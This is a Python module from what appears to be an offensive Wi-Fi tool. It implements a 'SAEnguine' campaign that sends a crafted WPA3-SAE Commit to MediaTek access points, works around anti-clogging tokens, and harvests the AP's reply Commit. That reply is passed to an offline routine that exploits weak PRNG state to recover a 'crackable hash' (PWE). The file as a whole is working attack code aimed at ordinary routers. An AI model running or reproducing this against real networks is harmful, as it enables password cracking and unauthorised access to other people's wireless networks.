"""Elicit one group-19 SAE Commit from a MediaTek AP: send our own Commit, keep the AP's reply, then
deauth our own session. No Confirm, no association."""

from __future__ import annotations

import asyncio
import logging
import secrets
from typing import Optional

from wifit3.crack import sae
from wifit3.crack.sae_recovery import recover_sae_capture
from wifit3.dot11 import build_deauth, mac_to_str, random_client_mac, status_description, str_to_mac
from wifit3.dot11.deauth import REASON_DEAUTH_LEAVING
from wifit3.dot11.ie import SaePwe
from wifit3.dot11.packet import AuthPacket, BeaconPacket, Packet
from wifit3.dot11.parser import WlanFrameParser
from wifit3.dot11.sae import (AUTH_SAE, AUTH_TR_SEQ_SAE_COMMIT, SaeGroup,
                              STATUS_ANTI_CLOGGING_TOKEN_REQUIRED, SaeCommitStatus, SaeCommit,
                              anti_clogging_token, build_sae_commit, parse_sae_commit)
from wifit3.models import AccessPoint
from wifit3.models.access_point import is_mediatek_sae
from wifit3.persist.sae_capture import SaeCapture
from wifit3.wlan.array import WlanArray
from wifit3.wlan.interface import WlanInterface

from . import treelog
from .campaign import Campaign

logger = logging.getLogger(__name__)


class SaeCommitCampaign(Campaign):
    """Harvest one AP SAE Commit, the input the offline PWE recovery needs."""

    button_id = "btn-saenguine"
    key = "saenguine"
    stoppable = True
    idle_label = "SAEnguine"
    run_label = "Stop SAEnguine"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap: AccessPoint) -> bool:
        """Shown for a MediaTek AP offering SAE; an AP sending no vendor IE never shows the button."""
        return is_mediatek_sae(ap)

    @classmethod
    def ineligible_reason(cls, ap: AccessPoint) -> Optional[str]:
        if ap.is_hidden:
            return "hidden SSID: the PWE is salted with it"
        return None

    def __init__(self, array: WlanArray, ap: AccessPoint, *, reply_timeout: float = 2.0):
        super().__init__(array, ap)
        self.reply_timeout = reply_timeout
        self.bssid_bytes = str_to_mac(ap.bssid)
        self.station_mac: Optional[bytes] = None
        self.commit_key: Optional[str] = None       # ap.sae_commits key of the Commit we elicited
        self.capture: Optional[SaeCapture] = None   # that Commit with its PWE; None when not crackable
        self.refusal_status: Optional[int] = None   # the status code the AP refused our Commit with
        self._reply: Optional[asyncio.Future[AuthPacket]] = None

    @property
    def client_mac(self) -> str:
        """The station MAC we send our Commit from."""
        return mac_to_str(self.station_mac)

    def status_under_card(self) -> str:
        return "● SAEnguine"

    def status_headlines(self, vault) -> list[str]:
        if self.refusal_status is not None:
            return ["[bold red]● No SAE Commit[/bold red]",
                    f"[dim]{status_description(self.refusal_status)}[/dim]"]
        if self.station_mac is None:
            return ["[bold cyan]● Eliciting an SAE Commit[/bold cyan]"]
        return ["[bold cyan]● Eliciting an SAE Commit[/bold cyan]",
                f"[dim]as {self.client_mac}[/dim]"]

    def recover_pwe(self) -> None:
        """Set ``capture`` to the elicited Commit with its PWE, or None when no weak PRNG state
        yields its scalar."""
        if self.commit_key is None:
            return
        self.capture = recover_sae_capture(self.ap, self.commit_key)
        if self.capture is None:
            self.log(treelog.branch("[bold orange1]No crackable hash[/bold orange1] [dim](PWE)[/dim] in AP's Commit"))
        else:
            self.log(treelog.branch("[bold green]Recovered crackable hash[/bold green] [dim](PWE)[/dim] from AP's Commit"))

    # ---- Driver -------------------------------------------------------------

    def _generate_commit(self, method: SaeCommitStatus) -> SaeCommit:
        """A fresh random scalar and point, as a client sends: the AP checks the point is on the
        curve, never the password behind it, since we never send the Confirm."""
        scalar = secrets.randbelow(sae.P256_ORDER - 2) + 2
        while True:
            element_x = secrets.randbelow(sae.P256_PRIME)
            y_squared = sae.curve_y_squared(element_x)
            if sae.is_quadratic_residue(y_squared):
                break
        return SaeCommit(sender=self.station_mac, receiver=self.bssid_bytes, method=method,
                         group=SaeGroup.P256, scalar=scalar, element_x=element_x,
                         element_y=sae.square_root(y_squared))

    def _on_frame(self, pkt: Packet) -> None:
        """Keep the AP's first Commit-sequence reply to our current Commit."""
        if self._reply is None or self._reply.done() or not isinstance(pkt, AuthPacket):
            return
        if pkt.source != self.ap.bssid or pkt.dest != self.client_mac:
            return
        if pkt.algorithm == AUTH_SAE and pkt.transaction_sequence == AUTH_TR_SEQ_SAE_COMMIT:
            self._reply.set_result(pkt)

    async def _send_leaving_deauth(self, iface: WlanInterface, count: int = 3) -> None:
        """Tear down the session our Commit opened, so the AP is not left holding it."""
        frame = build_deauth(self.bssid_bytes, self.station_mac, self.bssid_bytes,
                             REASON_DEAUTH_LEAVING)
        for _ in range(count):
            await iface.send_no_wait(frame)
            await asyncio.sleep(0.003)

    async def _loop(self) -> None:
        """Send a Commit (hunting-and-pecking unless the beacon says the AP is H2E-only) until the
        AP answers with its own Commit, refuses, or Stop."""
        self.refusal_status = None
        if not is_mediatek_sae(self.ap):
            return
        method = SaeCommitStatus.HUNT_AND_PECK
        if self.ap.last_beacon_frame is not None:
            beacon = WlanFrameParser.parse_80211_frame(self.ap.last_beacon_frame, 0)
            if isinstance(beacon, BeaconPacket) and beacon.elements.sae_pwe == SaePwe.HASH_TO_ELEMENT_ONLY:
                method = SaeCommitStatus.HASH_TO_ELEMENT

        lease = self.array.lease(channel=self.ap.channel, bssid=self.bssid_bytes)
        async with lease as iface:
            self.station_mac = lease.active_monitor_mac or random_client_mac()
            iface.register_rx_callback(self._on_frame)
            if method == SaeCommitStatus.HASH_TO_ELEMENT:
                method_name = "hash-to-element"
            else:
                method_name = "hunting-and-pecking"
            self.log(treelog.branch(f"Sending Auth ([cyan]{method_name}[/cyan] Commit)…"))
            try:
                token = b""
                while not self.stopped:
                    commit = self._generate_commit(method)
                    self._reply = asyncio.get_running_loop().create_future()
                    logger.debug("[SAE] Commit %s to %s as %s", method.name, self.ap.bssid,
                                 self.client_mac)
                    await iface.send_no_wait(build_sae_commit(commit, token))
                    try:
                        reply = await asyncio.wait_for(self._reply, self.reply_timeout)
                    except TimeoutError:
                        continue
                    ap_commit = parse_sae_commit(reply)
                    if ap_commit is not None:
                        self.commit_key = f"{ap_commit.scalar:064x}"
                        logger.info("[SAE] %s answered with a Commit (%s)", self.ap.bssid,
                                    ap_commit.method.name)
                        return
                    if reply.status == STATUS_ANTI_CLOGGING_TOKEN_REQUIRED:
                        token = anti_clogging_token(reply)
                        self.log(treelog.branch(f"anti-clogging token ({len(token)} bytes), "
                                                f"resending"))
                        continue
                    self.refusal_status = reply.status
                    self.log(treelog.branch(treelog.on_orange("refused")
                                            + f" [dim]({status_description(reply.status)})[/dim]"))
                    return
            finally:
                self._reply = None
                await self._send_leaving_deauth(iface)
                iface.unregister_rx_callback(self._on_frame)
